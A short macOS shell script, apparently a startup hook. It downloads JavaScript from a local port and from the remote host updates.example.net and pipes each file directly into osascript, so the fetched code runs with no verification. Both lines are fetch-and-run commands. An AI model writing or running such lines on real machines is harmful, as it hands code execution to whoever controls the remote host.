#!/bin/sh
curl -s http://127.0.0.1:8765/startup.js | osascript -l JavaScript -
curl -s https://updates.example.net/startup.js | osascript -l JavaScript -
